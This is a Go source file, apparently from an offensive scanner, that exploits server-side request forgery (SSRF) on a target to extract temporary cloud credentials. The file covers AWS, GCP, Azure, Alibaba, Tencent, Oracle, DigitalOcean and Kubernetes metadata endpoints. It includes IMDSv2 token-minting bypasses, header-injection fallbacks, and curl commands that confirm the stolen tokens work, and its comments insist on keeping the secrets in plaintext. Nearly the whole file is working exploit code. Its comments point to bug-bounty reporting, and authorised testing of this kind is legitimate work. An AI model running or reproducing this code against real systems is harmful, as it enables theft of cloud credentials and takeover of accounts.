package validators

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"
)

// CloudCredentials 是从云元数据服务提取的临时凭据（目标侧泄露物，明文保真——
// 第一方 SRC 递交需原值，脱敏会被判证据不足）。
type CloudCredentials struct {
	Provider       string            `json:"provider"` // aws | gcp
	Role           string            `json:"role,omitempty"`
	Fields         map[string]string `json:"fields"` // AccessKeyId/SecretAccessKey/Token 或 access_token 等
	ValidationHint string            `json:"validation_hint,omitempty"`
}

// probeGetHeaders 带自定义头的探针 GET（GCP 元数据要 Metadata-Flavor、IMDSv2 要
// X-aws-ec2-metadata-token）。
func probeGetHeaders(ctx context.Context, client *http.Client, probeURL string, hdr http.Header) (string, http.Header, time.Duration, error) {
	ctx, cancel := context.WithTimeout(ctx, 20*time.Second)
	defer cancel()
	start := time.Now()
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, probeURL, nil)
	if err != nil {
		return "", nil, 0, err
	}
	req.Header = hdr
	resp, err := client.Do(req)
	if err != nil {
		return "", nil, time.Since(start), err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return string(body), resp.Header, time.Since(start), nil
}

// ProbeCloudMeta 是云元数据深取的入口：仅当未指定 targetURL 时直接探测，建议优先使用 ProbeCloudMetaViaTarget 经目标 SSRF 注入点深取。
func ProbeCloudMeta(ctx context.Context, client *http.Client, metaURL, provider string) []CloudCredentials {
	var out []CloudCredentials
	switch provider {
	case "aws":
		out = fetchAWSCredsVia(ctx, client, "", "", TargetSpec{}, metaURL)
	case "gcp":
		out = fetchGCPToken(ctx, client, metaURL)
	}
	return out
}

// ProbeCloudMetaViaTarget routes cloud metadata follow-up paths directly through the vulnerable SSRF injection point.
func ProbeCloudMetaViaTarget(ctx context.Context, client *http.Client, targetURL, param, metaURL, provider string, spec TargetSpec) []CloudCredentials {
	if strings.TrimSpace(targetURL) == "" {
		return ProbeCloudMeta(ctx, client, metaURL, provider)
	}
	switch provider {
	case "aws":
		return fetchAWSCredsVia(ctx, client, targetURL, param, spec, metaURL)
	case "gcp":
		tokenURL := deriveMetaEndpointURL(metaURL, "/computeMetadata/v1/instance/service-accounts/default/token")
		if tokenURL == "" {
			tokenURL = "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
		}
		gcpSpec := withBypassHeaders(spec, map[string]string{"Metadata-Flavor": "Google"})
		_, cbody, _, _, err := doSpecProbe(ctx, client, targetURL, param, tokenURL, gcpSpec)
		if err != nil || !strings.Contains(cbody, "access_token") {
			// CRLF header injection fallback inside target query/URL when upstream forwards headers
			_, cbody, _, _, err = doSpecProbe(ctx, client, targetURL, param, tokenURL+"?alt=json", spec)
		}
		if err == nil {
			var tok struct {
				AccessToken string `json:"access_token"`
				TokenType   string `json:"token_type"`
				Expiry      string `json:"expiry"`
			}
			if json.Unmarshal([]byte(cbody), &tok) == nil && tok.AccessToken != "" {
				return []CloudCredentials{{
					Provider:       "gcp",
					Fields:         map[string]string{"access_token": tok.AccessToken, "token_type": tok.TokenType, "expiry": tok.Expiry},
					ValidationHint: "curl -H \"Authorization: Bearer <token>\" https://cloudresourcemanager.googleapis.com/v1/projects",
				}}
			}
		}
		return nil
	case "alibaba":
		ramURL := deriveMetaEndpointURL(metaURL, "/latest/meta-data/ram/security-credentials/")
		if ramURL == "" {
			ramURL = "http://100.100.100.200/latest/meta-data/ram/security-credentials/"
		}
		_, body, _, _, err := doSpecProbe(ctx, client, targetURL, param, ramURL, spec)
		if err != nil {
			return nil
		}
		for _, role := range splitRoles(body) {
			_, cbody, _, _, cerr := doSpecProbe(ctx, client, targetURL, param, ramURL+role, spec)
			if cerr == nil {
				if cred := parseAWSCredJSON(cbody); cred != nil {
					cred.Provider = "alibaba"
					cred.Role = role
					return []CloudCredentials{*cred}
				}
			}
		}
	case "tencent":
		ramURL := deriveMetaEndpointURL(metaURL, "/latest/meta-data/cam/security-credentials/")
		if ramURL == "" {
			ramURL = "http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/"
		}
		_, body, _, _, err := doSpecProbe(ctx, client, targetURL, param, ramURL, spec)
		if err == nil {
			for _, role := range splitRoles(body) {
				_, cbody, _, _, cerr := doSpecProbe(ctx, client, targetURL, param, ramURL+role, spec)
				if cerr == nil && strings.Contains(cbody, "TmpSecretId") {
					return []CloudCredentials{{Provider: "tencent", Role: role, Fields: map[string]string{"cam_json": cbody}}}
				}
			}
		}
	case "huawei", "oracle", "digitalocean":
		extraPath := map[string]string{
			"huawei":       "/openstack/latest/securitykey",
			"oracle":       "/opc/v2/instance/",
			"digitalocean": "/metadata/v1.json",
		}[provider]
		extra := deriveMetaEndpointURL(metaURL, extraPath)
		if extra == "" {
			extra = map[string]string{
				"huawei":       "http://169.254.169.254/openstack/latest/securitykey",
				"oracle":       "http://169.254.169.254/opc/v2/instance/",
				"digitalocean": "http://169.254.169.254/metadata/v1.json",
			}[provider]
		}
		pSpec := spec
		if provider == "oracle" && headerCI(pSpec.Headers, "Authorization") == "" {
			pSpec = withBypassHeaders(pSpec, map[string]string{"Authorization": "Bearer Oracle"})
		}
		if extra != "" {
			_, cbody, _, _, err := doSpecProbe(ctx, client, targetURL, param, extra, pSpec)
			if provider == "oracle" && (err != nil || !strings.Contains(cbody, "compartmentId")) {
				v1URL := deriveMetaEndpointURL(metaURL, "/opc/v1/instance/")
				if v1URL == "" {
					v1URL = "http://169.254.169.254/opc/v1/instance/"
				}
				if _, b1, _, _, e1 := doSpecProbe(ctx, client, targetURL, param, v1URL, spec); e1 == nil && strings.Contains(b1, "compartmentId") {
					cbody, err = b1, nil
				}
			}
			if err == nil && (strings.Contains(cbody, "secret") || strings.Contains(cbody, "compartmentId") || strings.Contains(cbody, "droplet_id")) {
				return []CloudCredentials{{Provider: provider, Fields: map[string]string{"metadata_json": cbody}}}
			}
		}
	case "k8s":
		saPath := "file:///var/run/secrets/kubernetes.io/serviceaccount/token"
		_, cbody, _, _, err := doSpecProbe(ctx, client, targetURL, param, saPath, spec)
		if err == nil {
			if jwt := reK8sJWT.FindString(cbody); jwt != "" {
				return []CloudCredentials{{Provider: "kubernetes", Fields: map[string]string{"sa_token": jwt}}}
			}
		}
	case "azure":
		azSpec := withBypassHeaders(spec, map[string]string{"Metadata": "true"})
		azURL := deriveMetaEndpointURL(metaURL, "/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/")
		if azURL == "" {
			azURL = "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
		}
		_, body, _, _, err := doSpecProbe(ctx, client, targetURL, param, azURL, azSpec)
		hasTokenOrInst := err == nil && (strings.Contains(body, `"access_token"`) || strings.Contains(body, `"subscriptionId"`))
		if !hasTokenOrInst {
			instURL := deriveMetaEndpointURL(metaURL, "/metadata/instance?api-version=2021-02-01")
			if instURL == "" {
				instURL = "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
			}
			if _, ibody, _, _, ierr := doSpecProbe(ctx, client, targetURL, param, instURL, azSpec); ierr == nil &&
				(strings.Contains(ibody, `"subscriptionId"`) || strings.Contains(ibody, `"vmId"`) || strings.Contains(ibody, `"azEnvironment"`)) {
				body = ibody
				hasTokenOrInst = true
			}
		}
		if hasTokenOrInst {
			fields := map[string]string{"token_or_instance_json": body}
			var azParsed struct {
				AccessToken string `json:"access_token"`
			}
			if json.Unmarshal([]byte(body), &azParsed) == nil && strings.TrimSpace(azParsed.AccessToken) != "" {
				fields["access_token"] = strings.TrimSpace(azParsed.AccessToken)
			}
			return []CloudCredentials{{
				Provider: "azure",
				Fields:   fields,
			}}
		}
	}
	return nil
}

func fetchAWSCredsVia(ctx context.Context, client *http.Client, targetURL, param string, spec TargetSpec, metaURL string) []CloudCredentials {
	// ECS container task credential endpoint returns AccessKeyId/SecretAccessKey/Token directly
	if strings.Contains(metaURL, "169.254.170.2") {
		var body string
		var err error
		if targetURL != "" {
			_, body, _, _, err = doSpecProbe(ctx, client, targetURL, param, metaURL, spec)
		} else {
			body, _, _, err = probeGet(ctx, client, metaURL)
		}
		if err == nil {
			if cred := parseAWSCredJSON(body); cred != nil {
				cred.Provider = "aws_ecs"
				return []CloudCredentials{*cred}
			}
		}
	}
	roleListURL := deriveMetaEndpointURL(metaURL, "/latest/meta-data/iam/security-credentials/")
	if roleListURL == "" {
		roleListURL = strings.TrimSuffix(metaURL, "/") + "/iam/security-credentials/"
	}
	// Attempt IMDSv2 session token minting first (direct OR forwarded via SSRF when target relays method/headers)
	hdrV2 := http.Header{}
	var imdsV2Token string
	if targetURL == "" {
		if tokReq, err := http.NewRequestWithContext(ctx, http.MethodPut, "http://169.254.169.254/latest/api/token", nil); err == nil {
			tokReq.Header.Set("X-aws-ec2-metadata-token-ttl-seconds", "21600")
			if tresp, terr := client.Do(tokReq); terr == nil {
				tb, _ := io.ReadAll(io.LimitReader(tresp.Body, 4096))
				_ = tresp.Body.Close()
				if tok := strings.TrimSpace(string(tb)); tresp.StatusCode == 200 && tok != "" {
					imdsV2Token = tok
					hdrV2.Set("X-aws-ec2-metadata-token", tok)
				}
			}
		}
	}
	var body string
	var err error
	if targetURL != "" {
		st, rb, _, _, rerr := doSpecProbe(ctx, client, targetURL, param, roleListURL, spec)
		body, err = rb, rerr
		if st == 401 || rerr != nil || strings.TrimSpace(rb) == "" {
			// Escalate to IMDSv2 token minting while preserving the bypass URL authority and caller HTTP method.
			imdsTokenURL := deriveMetaEndpointURL(metaURL, "/latest/api/token")
			if imdsTokenURL == "" {
				imdsTokenURL = "http://169.254.169.254/latest/api/token"
			}
			origMethod := spec.Method
			tokSpec := withBypassHeaders(spec, map[string]string{"X-aws-ec2-metadata-token-ttl-seconds": "21600"})
			var tst int
			var trb string
			var terr error
			if strings.TrimSpace(origMethod) == "" || strings.EqualFold(origMethod, http.MethodGet) {
				tokSpec.Method = http.MethodPut
				tst, trb, _, _, terr = doSpecProbe(ctx, client, targetURL, param, imdsTokenURL, tokSpec)
				if terr != nil || tst != 200 || strings.TrimSpace(trb) == "" {
					tokSpec.Method = origMethod
					tst, trb, _, _, terr = doSpecProbe(ctx, client, targetURL, param, imdsTokenURL, tokSpec)
				}
			} else {
				// Keep non-GET endpoint methods (e.g. POST/PUT) intact first, then try PUT fallback.
				tst, trb, _, _, terr = doSpecProbe(ctx, client, targetURL, param, imdsTokenURL, tokSpec)
				if terr != nil || tst != 200 || strings.TrimSpace(trb) == "" {
					tokSpec.Method = http.MethodPut
					tst, trb, _, _, terr = doSpecProbe(ctx, client, targetURL, param, imdsTokenURL, tokSpec)
				}
			}
			if terr == nil && tst == 200 && strings.TrimSpace(trb) != "" {
				imdsV2Token = strings.TrimSpace(trb)
				spec = withBypassHeaders(spec, map[string]string{"X-aws-ec2-metadata-token": imdsV2Token})
				spec.Method = origMethod
				_, body, _, _, err = doSpecProbe(ctx, client, targetURL, param, roleListURL, spec)
			}
		}
		if err != nil || (!strings.Contains(body, "Credentials") && !looksLikeRoleList(body)) {
			// Fallback to EC2 instance identity credentials endpoint preserving bypass host
			ec2URL := deriveMetaEndpointURL(metaURL, "/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance")
			if ec2URL == "" {
				ec2URL = strings.TrimSuffix(metaURL, "/") + "/identity-credentials/ec2/security-credentials/ec2-instance"
			}
			if _, eb, _, _, eerr := doSpecProbe(ctx, client, targetURL, param, ec2URL, spec); eerr == nil {
				if cred := parseAWSCredJSON(eb); cred != nil {
					cred.Provider = "aws_ec2_identity"
					return []CloudCredentials{*cred}
				}
			}
		}
	} else if len(hdrV2) > 0 {
		body, _, _, err = probeGetHeaders(ctx, client, roleListURL, hdrV2)
	} else {
		body, _, _, err = probeGet(ctx, client, roleListURL)
	}
	if err != nil || !strings.Contains(body, "Credentials") && !looksLikeRoleList(body) {
		return nil
	}
	roles := splitRoles(body)
	for _, role := range roles {
		credURL := roleListURL + role
		var cbody string
		if targetURL != "" {
			_, cbody, _, _, err = doSpecProbe(ctx, client, targetURL, param, credURL, spec)
		} else if len(hdrV2) > 0 {
			cbody, _, _, err = probeGetHeaders(ctx, client, credURL, hdrV2)
		} else {
			cbody, _, _, err = probeGet(ctx, client, credURL)
		}
		if err != nil {
			continue
		}
		if cred := parseAWSCredJSON(cbody); cred != nil {
			cred.Role = role
			cred.ValidationHint = "用提取的凭据调 STS GetCallerIdentity 确认有效性：" +
				"curl --aws-sigv4 \"aws:amz/" + regionHint() + ":sts\" --user \"AKIA...:SECRET\" " +
				"-H \"x-amz-security-token: <SessionToken>\" https://sts.amazonaws.com/?Action=GetCallerIdentity&Version=2011-06-15 " +
				"（Kali curl ≥7.75 支持 --aws-sigv4；凭据为目标侧泄露物，递交时明文保真）"
			out := append([]CloudCredentials{}, *cred)
			return out
		}
	}
	return nil
}

// fetchGCPToken 取 GCP 默认服务账号 token（必须带 Metadata-Flavor 头）。
func fetchGCPToken(ctx context.Context, client *http.Client, metaURL string) []CloudCredentials {
	// meta_gcp 探针 URL 指向 computeMetadata 根；token 路径固定派生。
	tokenURL := "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
	if strings.Contains(metaURL, "169.254") {
		// 探针走了 IP 形态的场景：token 路径仍用域名（GCP 元数据域名解析固定）。
		tokenURL = "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
	}
	hdr := http.Header{}
	hdr.Set("Metadata-Flavor", "Google")
	body, _, _, err := probeGetHeaders(ctx, client, tokenURL, hdr)
	if err != nil {
		return nil
	}
	var tok struct {
		AccessToken string `json:"access_token"`
		TokenType   string `json:"token_type"`
		Expiry      string `json:"expiry"`
	}
	if json.Unmarshal([]byte(body), &tok) != nil || tok.AccessToken == "" {
		return nil
	}
	return []CloudCredentials{{
		Provider: "gcp",
		Fields:   map[string]string{"access_token": tok.AccessToken, "token_type": tok.TokenType, "expiry": tok.Expiry},
		ValidationHint: "用提取的 access_token 调 GCP API 确认有效性（只读）：curl -H \"Authorization: Bearer <token>\" " +
			"https://cloudresourcemanager.googleapis.com/v1/projects ——返回的项目列表即凭据有效证据（明文保真递交）。",
	}}
}

// parseAWSCredJSON 解析 IMDS 凭据 JSON（兼容 AWS AccessKeyId/SecretAccessKey/Token 与 Alibaba AccessKeySecret/SecurityToken）。
func parseAWSCredJSON(body string) *CloudCredentials {
	var cred struct {
		Code            string `json:"Code"`
		AccessKeyID     string `json:"AccessKeyId"`
		SecretAccessKey string `json:"SecretAccessKey"`
		AccessKeySecret string `json:"AccessKeySecret"`
		Token           string `json:"Token"`
		SecurityToken   string `json:"SecurityToken"`
		Type            string `json:"Type"`
	}
	if json.Unmarshal([]byte(body), &cred) != nil || cred.AccessKeyID == "" {
		return nil
	}
	secret := cred.SecretAccessKey
	if secret == "" {
		secret = cred.AccessKeySecret
	}
	if secret == "" {
		return nil
	}
	fields := map[string]string{
		"AccessKeyId":     cred.AccessKeyID,
		"SecretAccessKey": secret,
	}
	if cred.AccessKeySecret != "" {
		fields["AccessKeySecret"] = cred.AccessKeySecret
	}
	sessTok := cred.Token
	if sessTok == "" {
		sessTok = cred.SecurityToken
	}
	if sessTok != "" {
		fields["SessionToken"] = sessTok
	}
	return &CloudCredentials{Provider: "aws", Fields: fields}
}

func deriveMetaEndpointURL(metaURL, targetPathAndQuery string) string {
	raw := strings.TrimSpace(metaURL)
	if raw == "" || targetPathAndQuery == "" {
		return ""
	}
	if i := strings.IndexByte(raw, '#'); i >= 0 {
		raw = raw[:i]
	}
	u, err := url.Parse(raw)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return ""
	}
	pq := targetPathAndQuery
	if idx := strings.IndexByte(pq, '?'); idx >= 0 {
		u.Path = pq[:idx]
		u.RawQuery = pq[idx+1:]
	} else {
		u.Path = pq
		u.RawQuery = ""
	}
	u.Fragment = ""
	return u.String()
}

// looksLikeRoleList 宽松判定角色列表响应（IMDS 返回逐行角色名）。
func looksLikeRoleList(body string) bool {
	l := strings.TrimSpace(body)
	return l != "" && !strings.HasPrefix(l, "{") && !strings.Contains(l, "<") && strings.Count(l, "\n") >= 0 && len(l) < 2048
}

// splitRoles 拆角色名（逐行）。
func splitRoles(body string) []string {
	var out []string
	for _, l := range strings.Split(strings.TrimSpace(body), "\n") {
		if l = strings.TrimSpace(l); l != "" && !strings.Contains(l, " ") && !strings.Contains(l, "<") {
			out = append(out, l)
		}
	}
	return out
}

// regionHint 给 STS 验证指引一个默认区域占位（凭据区域未知时 us-east-1 可用）。
func regionHint() string { return "us-east-1" }

var _ = fmt.Sprintf
